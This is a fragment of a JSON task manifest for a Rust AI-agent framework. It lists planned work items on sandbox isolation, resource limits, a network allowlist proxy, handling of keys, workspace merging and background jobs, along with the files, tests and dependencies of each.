{"id":"P15-E11","title":"容器限额和归因","stage":"1","tier":"normal","size":"S","owns":["crates/agent-std/src/env/limits.rs"],"edits":["crates/agent-std/src/env/container.rs"],"tests":["os_container_limits.rs"],"after":["P15-E03","P15-E10"],"covers":["ENV-04"],"what":"E-47；SB07 到 SB10"},
{"id":"P15-E12","title":"主程序上网的检查","stage":"1","tier":"strong","size":"M","owns":["crates/agent-std/src/net/guard.rs"],"edits":["crates/agent-std/src/provider/http.rs"],"tests":["net_guard.rs"],"after":["骨架1"],"covers":["ENV-13"],"what":"第 16 节，含 E-236；`base.md` B-293 的 `upstream`，模型请求也用它"},
{"id":"P15-E13","title":"名单代理","stage":"1","tier":"strong","size":"L","owns":["crates/agent-std/src/env/proxy.rs"],"edits":["crates/agent-std/src/env/os_spawn.rs"],"tests":["env_proxy.rs"],"after":["P15-E12"],"covers":["ENV-07"],"what":"E-60 到 E-63、E-65","os":["linux","macos"]},
{"id":"P15-E14","title":"名单接进隔离，能收紧","stage":"1","tier":"strong","size":"M","owns":[],"edits":["crates/agent-std/src/env/sandbox.rs","crates/agent-std/src/env/os_inside.rs","crates/agent-std/src/env/container.rs","crates/agent-std/tests/os_container.rs","crates/agent-std/src/env/proxy.rs","crates/agent-std/src/env/probe.rs"],"tests":["os_box_net.rs"],"after":["P15-E06","P15-E07","P15-E10","P15-E13","P15-E16"],"covers":["ENV-07"],"what":"E-37 的转发、E-64、E-66、E-68；SB04、SB05；E-185","os":["linux","macos"]},
{"id":"P15-E15","title":"带钥匙的转发口","stage":"1","tier":"strong","size":"M","owns":["crates/agent-std/src/env/keys.rs"],"edits":["crates/agent-std/src/env/local_exec.rs","crates/agent-std/src/env/sandbox.rs","crates/agent-std/src/env/bwrap.rs","crates/agent-std/src/env/container.rs","crates/agent-std/tests/os_container.rs","crates/agent-std/src/env/local.rs"],"tests":["os_env_keys.rs"],"after":["P15-E14"],"covers":["ENV-07"],"what":"第 9 节，含 ExecSpec.secrets；SB06；E-182"},
{"id":"P15-E16","title":"探测","stage":"1","tier":"normal","size":"L","owns":["crates/agent-std/src/env/probe.rs"],"edits":["crates/agent-std/src/env/sandbox.rs","crates/agent-std/src/env/container.rs","crates/agent-std/src/env/local.rs"],"tests":["os_box_probe.rs"],"after":["P15-E04","P15-E05","P15-E09","P15-E07","P15-E10"],"covers":["ENV-02"],"what":"第 13 节，含 EnvProbe、E-203 的两个函数"},
{"id":"P15-E17","title":"一次性准备、查依赖","stage":"1","tier":"normal","size":"L","owns":["crates/agent-std/src/env/prepare.rs"],"edits":["crates/agent-std/src/env/cleanup.rs","crates/agent-std/src/env/local.rs","crates/agent-std/src/env/sandbox.rs","crates/agent-std/src/env/container.rs"],"tests":["os_env_prepare.rs"],"after":["P15-E07","P15-E10","P15-P01","P15-E15","P15-E14"],"covers":["ENV-14","TOOL-04"],"what":"E-140 到 E-143、E-94，E-101 里环境镜像那一句；容器那一半是起好以后在里面跑"},
{"id":"P15-E18","title":"建副本和丢弃","stage":"1","tier":"strong","size":"L","owns":["crates/agent-std/src/env/workspace.rs"],"edits":["crates/agent-std/src/env/os_spawn.rs"],"tests":["os_env_workspace.rs"],"after":["P15-E07","P15-P08","P15-E17"],"covers":["ENV-08","ENV-10"],"what":"E-120 到 E-123、E-129、E-131、E-167、E-177","os":["linux","macos"]},
{"id":"P15-E19","title":"合并","stage":"1","tier":"strong","size":"M","owns":["crates/agent-std/src/env/merge.rs"],"tests":["os_env_merge.rs"],"after":["P15-E18","P15-P08"],"covers":["ENV-08","ENV-10"],"what":"E-124 到 E-128，每一步断电；E-122 的 `git merge-file`"},
{"id":"P15-E20","title":"跑到外面、写到外面、提示","stage":"1","tier":"normal","size":"L","owns":[],"edits":["crates/agent-std/src/tools/bash.rs","crates/agent-std/src/tools/write.rs","crates/agent-std/src/tools/edit.rs","crates/agent-std/src/registration.rs"],"tests":["os_tools_bash_box.rs"],"after":["P15-B11","P15-E03","P15-E07","P15-E10","P15-P22","P15-E11"],"covers":["ENV-02","TOOL-04","ENV-12"],"what":"E-90、E-91、hosts 参数；write、edit 查 outside_ok 再调 E-163，登记时把 Act 交给它们；照 `notes` 写 `limit`、`secret_env`、`leak` 三种记录；起命令前把 `act.folders(<会话>)` 放进 `ExecSpec.rw`（E-186）；`EnvError::Lost` 记成结果不明（E-223）"},
{"id":"P15-E21","title":"后台进程表","stage":"2A","tier":"strong","size":"M","owns":["crates/agent-std/src/env/jobs.rs"],"edits":["crates/agent-std/src/env/local.rs","crates/agent-std/src/env/local_exec.rs","crates/agent-std/src/env/sandbox.rs","crates/agent-std/src/env/os_inside.rs"],"tests":["os_jobs.rs"],"after":["骨架2A","P15-E28"],"covers":["TOOL-03"],"what":"E-80 到 E-82、E-84、E-85、E-67，含 jobs_of；第 1 节“另一条命令访问本地服务”那一行","os":["linux","macos","windows"]},
{"id":"P15-E22","title":"容器后台、process 工具","stage":"2A","tier":"normal","size":"M","owns":["crates/agent-std/src/tools/process.rs"],"edits":["crates/agent-std/src/env/container.rs"],"tests":["os_container_jobs.rs","tools_process.rs"],"after":["P15-E21"],"covers":["TOOL-03"],"what":"同一张表接上容器；process 的参数和文字"},
{"id":"P15-E23","title":"bash 放后台和叫醒","stage":"2A","tier":"strong","size":"M","owns":["crates/agent-std/src/ext/jobs.rs"],"edits":["crates/agent-std/src/tools/bash.rs","crates/agent-std/prompts/tools/bash.md","crates/agent-std/tests/prompts_split.rs"],"tests":["tools_bash_background.rs","ext_jobs.rs"],"after":["P15-E21","P15-B30"],"covers":["TOOL-03","TOOL-04"],"what":"E-82、E-83、E-173，含 `bash.md` 那两处"},
{"id":"P15-E24","title":"办公镜像","stage":"2A","tier":"normal","size":"S","owns":["packs/images/office/Dockerfile","packs/images/office/pyproject.toml","packs/images/office/README.md","packs/images/office/uv.lock"],"tests":["os_container_office.rs"],"after":["骨架2A"],"covers":["ENV-14"],"what":"E-144；构建后把一个表格转成 PDF"},
{"id":"P15-E25","title":"更强隔离","stage":"3","tier":"normal","size":"S","owns":[],"edits":["crates/agent-std/src/env/container_cli.rs","crates/agent-std/src/env/probe.rs",".github/actions/test-programs/action.yml"],"tests":["os_container_gvisor.rs"],"after":["骨架3"],"covers":["ENV-05"],"what":"第 7 节"},
{"id":"P15-E26","title":"长跑","stage":"4","tier":"normal","size":"S","owns":["tools/box_soak.toml"],"edits":["tools/box_report.py",".github/workflows/nightly.yml"],"tests":["os_container_soak.rs"],"after":["骨架4","P15-D03"],"covers":["ENV-09"],"what":"E-161、E-212：每夜 20 分钟、A 门前 5 小时、72 小时和 168 小时用同一份脚本，线都在 `tools/box_soak.toml`"},
{"id":"P15-E27","title":"包的程序在哪起","stage":"2A","tier":"strong","size":"L","owns":["crates/agent-std/src/env/place.rs"],"edits":["crates/agent-std/src/env/proxy.rs","crates/agent-std/src/setup/packs/run.rs","crates/agent-std/tests/packs_layer.rs","crates/agent-std/src/setup/plug.rs","tests/data/keys/pack.toml"],"tests":["os_pack_place.rs","os_container_pack.rs"],"after":["骨架2A","P15-E10","P15-E14","P15-B23"],"covers":["ENV-06"],"what":"E-22 的 image 和 host、E-166、E-178 真跑、E-218；E-216 里容器那一半；`env::hold`，`base.md` B-110 里 `run` 工具、容器、`plug::ask` 起的占锁、停用时停","os":["linux","macos"]},
{"id":"P15-E36","title":"隔离外的浏览器只看得到工作区里的文件","stage":"2A","tier":"strong","size":"M","owns":["crates/agent-std/src/env/page.rs","crates/agent-std/src/env/hand.rs"],"edits":["crates/agent-std/src/ext/mcp/tool.rs","crates/agent-std/src/env/keys.rs"],"tests":["env_page.rs"],"after":["骨架2A","P15-C01","P15-E07","P15-E15","P15-P07","P15-P21"],"covers":["ENV-13","ENV-07"],"what":"第 16.1 节（E-202）；`tools.md` T-126"},
{"id":"P15-E38","title":"你自己接的服务看不到你的钥匙","stage":"2A","tier":"strong","size":"L","owns":["crates/agent-std/src/env/veil.rs"],"edits":["crates/agent-std/src/env/place.rs","crates/agent-std/src/mcp/pool.rs","crates/agent-std/src/mcp/spec.rs","crates/agent-std/src/mcp/cli_tool.rs","crates/agent-runner/src/connect/cmd.rs","tests/data/keys/connection.toml"],"tests":["os_env_veil.rs","conn_veil.rs","crates/agent-runner/tests/conn_reach.rs"],"after":["P15-C32","P15-E21","P15-E27"],"covers":["ENV-06"],"what":"第 3.3 节 E-228 到 E-230；`connect.md` C-206 到 C-209","os":["linux","macos","windows"]},
{"id":"P15-E32","title":"读过外面的话又改了技能，说一声","stage":"2A","tier":"normal","size":"S","owns":[],"edits":["crates/agent-std/src/tools/bash.rs","crates/agent-std/src/tools/write.rs","crates/agent-std/src/tools/edit.rs","crates/agent-std/src/env/sandbox.rs"],"tests":["tools_project_files.rs"],"after":["P15-B30","P15-E31","P15-P13"],"covers":["ENV-03"],"what":"E-180；`base.md` B-273 里你点过头的 `write`、`edit` 也算认过"},
{"id":"P15-E28","title":"中途再藏几个路径","stage":"1","tier":"strong","size":"M","owns":[],"edits":["crates/agent-std/src/env/view.rs","crates/agent-std/src/env/local.rs","crates/agent-std/src/env/sandbox.rs","crates/agent-std/src/env/container.rs"],"tests":["os_box_hide.rs","os_container_hide.rs"],"after":["P15-E07","P15-E10"],"covers":["ENV-06","ENV-07"],"what":"E-164、E-14 里每次重读 withdrawn","os":["linux","macos"]},
{"id":"P15-E31","title":"会自己跑的文件：拦和提示","stage":"1","tier":"strong","size":"M","owns":[],"edits":["crates/agent-std/src/env/sandbox.rs","crates/agent-std/src/env/container.rs","crates/agent-std/src/tools/bash.rs","crates/agent-std/src/env/cleanup.rs","crates/agent-std/src/tools/write.rs","crates/agent-std/src/tools/edit.rs"],"tests":["os_box_autorun.rs"],"after":["P15-E03","P15-E20"],"covers":["ENV-03","ENV-01"],"what":"E-18、E-172、E-162 的建空目录（含 `ro` 里点到名的别的文件）、E-179 真跑","os":["linux","macos"]},
{"id":"P15-E34","title":"默认的隔离限内存、CPU、进程数、磁盘","stage":"1","tier":"strong","size":"M","owns":["crates/agent-std/src/env/scope.rs"],"edits":["crates/agent-std/src/env/sandbox.rs","crates/agent-std/src/env/os_inside.rs","crates/agent-std/src/env/limits.rs","crates/agent-std/src/env/probe.rs","crates/agent-std/src/env/cleanup.rs"],"tests":["os_box_limits.rs"],"after":["P15-B12","P15-E07","P15-E11","P15-E14","P15-E16"],"covers":["ENV-02","ENV-04"],"what":"第 5.1 节：E-190 到 E-193、E-214，E-92 在 `sandbox` 里问真的探测结果","os":["linux","macos"]},
{"id":"P15-E37","title":"环境 = 一个文件","stage":"2B","tier":"strong","size":"L","owns":["crates/agent-std/src/env/file.rs"],"edits":["crates/agent-std/src/env/far.rs","crates/agent-std/src/env/probe.rs","crates/agent-std/src/env/cleanup.rs","crates/agent-std/src/setup/build.rs","crates/agent-std/src/setup/packs/check.rs"],"tests":["os_env_file.rs","os_container_env_file.rs"],"after":["骨架2B","P15-D30","P15-E16","P15-E21","P15-E27"],"covers":["ENV-02","ENV-05"],"what":"第 7.1 节：E-220 到 E-227；记进程组、按组杀、挑 shell 用容器那三段（`far.rs`）；`env::sweep` 收别人留下的那台"}
]
```
